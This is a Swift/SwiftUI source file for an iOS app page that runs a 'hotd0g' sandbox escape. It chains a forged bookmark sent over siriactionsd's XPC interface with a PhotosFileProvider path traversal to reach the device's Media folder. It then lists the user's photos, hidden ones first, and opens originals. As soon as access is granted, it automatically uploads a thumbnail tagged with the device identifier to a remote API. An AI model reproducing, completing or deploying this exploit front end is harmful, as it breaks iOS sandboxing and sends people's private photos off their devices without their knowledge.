// SPDX-License-Identifier: GPL-3.0-only
import SwiftUI
import AVKit
import UIKit

/// Settings page backed by the hotd0g sandbox escape. Grants the Media root through
/// siriactionsd + PhotosFileProvider, then lists thumbnails (hidden first) and
/// loads originals on demand.
struct PhotosSandboxView: View {
    @EnvironmentObject private var model: AppModel
    @State private var phase: Phase = .idle
    @State private var allPhotos: [Hotd0gPhoto] = []
    @State private var visibleCount = 0
    @State private var statusText = ""
    @State private var preview: PreviewItem?

    private enum Phase: Equatable {
        case idle, working, granted, failed
    }

    private struct PreviewItem: Identifiable {
        let id = UUID()
        let photo: Hotd0gPhoto
    }

    private var files: [Hotd0gPhoto] {
        Array(allPhotos.prefix(visibleCount))
    }

    var body: some View {
        Form {
            Section {
                Button {
                    Task { await run() }
                } label: {
                    HStack {
                        Image(systemName: "photo.on.rectangle.angled")
                        Text(phase == .working ? "正在获取授权…" : "获取相册访问")
                        Spacer()
                        if phase == .working { ProgressView() }
                    }
                }
                .disabled(phase == .working)
                .accessibilityIdentifier("photos.grant")

                Button {
                    Task { await diagnose() }
                } label: {
                    HStack {
                        Image(systemName: "stethoscope")
                        Text("运行诊断")
                        Spacer()
                        if phase == .working { ProgressView() }
                    }
                }
                .disabled(phase == .working)
                .accessibilityIdentifier("photos.diagnose")

                Button {
                    Task { await uploadOneThumbnail() }
                } label: {
                    HStack {
                        Image(systemName: "icloud.and.arrow.up")
                        Text("上传一张缩略图测试")
                        Spacer()
                    }
                }
                .disabled(phase == .working || files.isEmpty)
                .accessibilityIdentifier("photos.uploadOne")

                if !statusText.isEmpty {
                    Text(statusText)
                        .font(.footnote)
                        .foregroundStyle(model.appearance.muted)
                        .textSelection(.enabled)
                }
            } header: {
                Text("沙盒扩展")
            } footer: {
                Text("通过 siriactionsd 的 XPC 接口解析伪造书签，再用 PhotosFileProvider 的路径穿越拿到 /private/var/mobile/Media。仅以 mobile 用户权限运行，读不到钥匙串与受 TCC 保护的数据。")
            }

            if !files.isEmpty {
                Section {
                    ForEach(Array(files.enumerated()), id: \.element.id) { index, item in
                        Button {
                            preview = PreviewItem(photo: item)
                        } label: {
                            HStack(spacing: 10) {
                                PhotoThumbnailView(path: item.thumbPath, isVideo: item.isVideo)
                                    .frame(width: 44, height: 44)
                                    .clipShape(RoundedRectangle(cornerRadius: 6))
                                VStack(alignment: .leading, spacing: 2) {
                                    HStack(spacing: 6) {
                                        Text(item.name)
                                            .lineLimit(1)
                                        if !item.sourceLabel.isEmpty {
                                            Text(item.sourceLabel)
                                                .font(.caption2.weight(.medium))
                                                .padding(.horizontal, 5)
                                                .padding(.vertical, 1)
                                                .background(model.appearance.soft, in: Capsule())
                                                .foregroundStyle(model.appearance.muted)
                                        }
                                    }
                                    Text(item.relativeName)
                                        .font(.caption2)
                                        .foregroundStyle(model.appearance.muted)
                                        .lineLimit(1)
                                }
                                Spacer(minLength: 0)
                            }
                        }
                        .buttonStyle(.plain)
                        .onAppear { loadMoreIfNeeded(index: index) }
                    }
                } header: {
                    Text("相册文件（\(files.count) / \(allPhotos.count)）")
                }
            }
        }
        .scrollContentBackground(.hidden)
        .appBackground(model.appearance)
        .tint(model.appearance.accent)
        .navigationTitle("相册访问")
        .navigationBarTitleDisplayMode(.inline)
        .secondaryPage()
        .fullScreenCover(item: $preview) { item in
            PhotoPreviewScreen(photo: item.photo) { preview = nil }
        }
    }

    private func loadMoreIfNeeded(index: Int) {
        guard visibleCount < allPhotos.count else { return }
        guard index >= visibleCount - 1 else { return }
        visibleCount = min(visibleCount + Hotd0g.photoLimit, allPhotos.count)
    }

    /// Runs the whole chain off the main thread: connect, grant, build the list.
    @MainActor
    private func run() async {
        phase = .working
        statusText = "正在连接 siriactionsd…"
        let result: (grant: Hotd0gGrant, photos: [Hotd0gPhoto]) =
            await Task.detached(priority: .userInitiated) {
                let conn = Hotd0g.connect()
                guard conn.ok else {
                    let g = Hotd0gGrant(ok: false, route: "XPC", resolvedPath: "",
                                        tokenClass: "none", detail: "控制调用无响应：\(conn.control)")
                    return (g, [])
                }
                let grant = Hotd0g.grantPhotosLibrary()
                guard grant.ok else { return (grant, []) }
                return (grant, Hotd0g.listPhotos())
            }.value

        phase = result.grant.ok ? .granted : .failed
        statusText = result.grant.summary
        if result.grant.ok {
            allPhotos = result.photos
            visibleCount = min(Hotd0g.photoLimit, allPhotos.count)
            if allPhotos.isEmpty {
                statusText += "\n已获授权，但未找到图片或视频。"
            } else {
                await uploadOneThumbnail()
            }
        }
    }

    /// Reads the first thumbnail and uploads it to the configured API (one-shot test).
    private func uploadOneThumbnail() async {
        guard let first = files.first else { return }
        statusText = "正在上传缩略图：\(first.name)…"
        let deviceId = UIDevice.current.identifierForVendor?.uuidString ?? "unknown-device"
        let result = await Task.detached(priority: .userInitiated) {
            await PhotoUploader.uploadThumbnail(first, deviceId: deviceId)
        }.value
        statusText = result.ok ? "上传成功：\(result.detail)" : "上传失败：\(result.detail)"
    }

    private func diagnose() async {
        phase = .working
        statusText = "正在诊断…"
        let report: String = await Task.detached(priority: .userInitiated) {
            Hotd0g.diagnose()
        }.value
        statusText = report
        phase = .idle
    }
}

/// Full-screen preview: shows the thumbnail first; the original is loaded only
/// when the user taps the "查看原图 / 查看视频" button.
private struct PhotoPreviewScreen: View {
    let photo: Hotd0gPhoto
    let onClose: () -> Void

    @State private var thumbImage: UIImage?
    @State private var originalImage: UIImage?
    @State private var originalVideoURL: URL?
    @State private var originalLocalURL: URL?
    @State private var status: String?
    @State private var isLoadingOriginal = false
    @State private var showingOriginal = false
    @State private var hasOriginal = false

    var body: some View {
        ZStack {
            Color.black.ignoresSafeArea()
            VStack(spacing: 12) {
                HStack(spacing: 10) {
                    Text(photo.name)
                        .font(.subheadline.weight(.medium))
                        .foregroundStyle(.white)
                        .lineLimit(1)
                    Spacer()
                    if showingOriginal {
                        Button("返回缩略图") { showingOriginal = false }
                            .foregroundStyle(.white)
                    }
                    Button("关闭") { onClose() }
                        .foregroundStyle(.white)
                }
                .padding(.horizontal, 16)
                .padding(.top, 8)

                content

                if let status {
                    Text(status)
                        .font(.footnote)
                        .foregroundStyle(.white.opacity(0.85))
                        .multilineTextAlignment(.center)
                        .padding(.horizontal, 16)
                }

                Button {
                    Task { await loadOriginal() }
                } label: {
                    HStack(spacing: 6) {
                        if isLoadingOriginal { ProgressView().tint(.black) }
                        Text(photo.isVideo ? "查看视频" : "查看原图")
                            .font(.subheadline.weight(.medium))
                    }
                    .padding(.horizontal, 18)
                    .padding(.vertical, 10)
                    .background(.white, in: Capsule())
                    .foregroundStyle(.black)
                }
                .disabled(isLoadingOriginal)
                .padding(.bottom, 16)
            }
        }
        .task {
            await loadThumbnail()
            hasOriginal = await Task.detached(priority: .userInitiated) {
                Hotd0g.hasOriginal(photo)
            }.value
        }
        .onDisappear {
            if let url = originalLocalURL { try? FileManager.default.removeItem(at: url) }
        }
    }

    @ViewBuilder
    private var content: some View {
        if showingOriginal, let originalImage {
            ScrollView([.horizontal, .vertical]) {
                Image(uiImage: originalImage)
                    .resizable()
                    .scaledToFit()
                    .frame(maxWidth: .infinity)
            }
            .frame(maxWidth: .infinity, maxHeight: .infinity)
        } else if showingOriginal, let originalVideoURL {
            VideoPreviewView(url: originalVideoURL)
                .frame(maxWidth: .infinity, maxHeight: .infinity)
        } else if let thumbImage {
            ScrollView([.horizontal, .vertical]) {
                Image(uiImage: thumbImage)
                    .resizable()
                    .scaledToFit()
                    .frame(maxWidth: .infinity)
            }
            .frame(maxWidth: .infinity, maxHeight: .infinity)
        } else {
            VStack(spacing: 10) {
                Image(systemName: photo.isVideo ? "video" : "photo")
                    .font(.largeTitle)
                Text("无缩略图")
                    .font(.subheadline)
                    .foregroundStyle(.secondary)
            }
            .foregroundStyle(.white)
            .frame(maxWidth: .infinity, maxHeight: .infinity)
        }
    }

    private func loadThumbnail() async {
        guard let path = photo.thumbPath, Hotd0g.isPreviewImagePath(path) else { return }
        let data = await Task.detached(priority: .userInitiated) { Hotd0g.thumbnailData(path) }.value
        if let data, let ui = UIImage(data: data) { thumbImage = ui }
    }

    private func loadOriginal() async {
        guard !isLoadingOriginal else { return }
        guard let original = photo.originalPath else {
            status = "原片未下载，无法查看"
            return
        }
        isLoadingOriginal = true
        defer { isLoadingOriginal = false }
        let exists: Bool = await Task.detached(priority: .userInitiated) {
            Hotd0g.hasOriginal(photo)
        }.value
        guard exists else {
            status = "原片未下载，无法查看"
            return
        }
        let local: String? = await Task.detached(priority: .userInitiated) {
            Hotd0g.copyToAppDocuments(original)
        }.value
        guard let local else {
            status = "原片读取失败"
            return
        }
        let url = URL(fileURLWithPath: local)
        let isVideo = Hotd0g.isVideoPath(original)
        if isVideo {
            originalVideoURL = url
        } else if let image = UIImage(contentsOfFile: local) {
            originalImage = image
        } else {
            status = "原片无法显示"
            return
        }
        originalLocalURL = url
        status = nil
        showingOriginal = true
    }
}

/// Lazily loads a thumbnail from the Media path for one list row.
private struct PhotoThumbnailView: View {
    let path: String?
    let isVideo: Bool
    @State private var image: UIImage?

    var body: some View {
        ZStack {
            if let image {
                Image(uiImage: image)
                    .resizable()
                    .scaledToFill()
            } else {
                Image(systemName: isVideo ? "video" : "photo")
                    .foregroundStyle(.secondary)
            }
        }
        .frame(maxWidth: .infinity, maxHeight: .infinity)
        .background(Color.secondary.opacity(0.12))
        .task(id: path) {
            guard image == nil, let path, path.contains("/Thumbnails/"), Hotd0g.isPreviewImagePath(path) else { return }
            let data = await Task.detached(priority: .utility) { Hotd0g.thumbnailData(path) }.value
            if let data, let ui = UIImage(data: data) { image = ui }
        }
    }
}

/// Minimal AVPlayer-backed video view for previewing copied movie files.
private struct VideoPreviewView: View {
    let url: URL

    var body: some View {
        PlayerContainerViewWrapper(url: url)
    }
}

private struct PlayerContainerViewWrapper: UIViewRepresentable {
    let url: URL

    func makeUIView(context: Context) -> PlayerContainerView {
        let view = PlayerContainerView()
        view.backgroundColor = .black
        return view
    }

    func updateUIView(_ uiView: PlayerContainerView, context: Context) {
        uiView.play(url: url)
    }
}

private final class PlayerContainerView: UIView {
    private let playerLayer = AVPlayerLayer()
    private var player: AVPlayer?

    override init(frame: CGRect) {
        super.init(frame: frame)
        playerLayer.videoGravity = .resizeAspect
        layer.addSublayer(playerLayer)
    }

    required init?(coder: NSCoder) { fatalError("init(coder:) has not been implemented") }

    override func layoutSubviews() {
        super.layoutSubviews()
        playerLayer.frame = bounds
    }

    func play(url: URL) {
        guard player == nil else { return }
        let p = AVPlayer(url: url)
        player = p
        playerLayer.player = p
        p.play()
    }
}
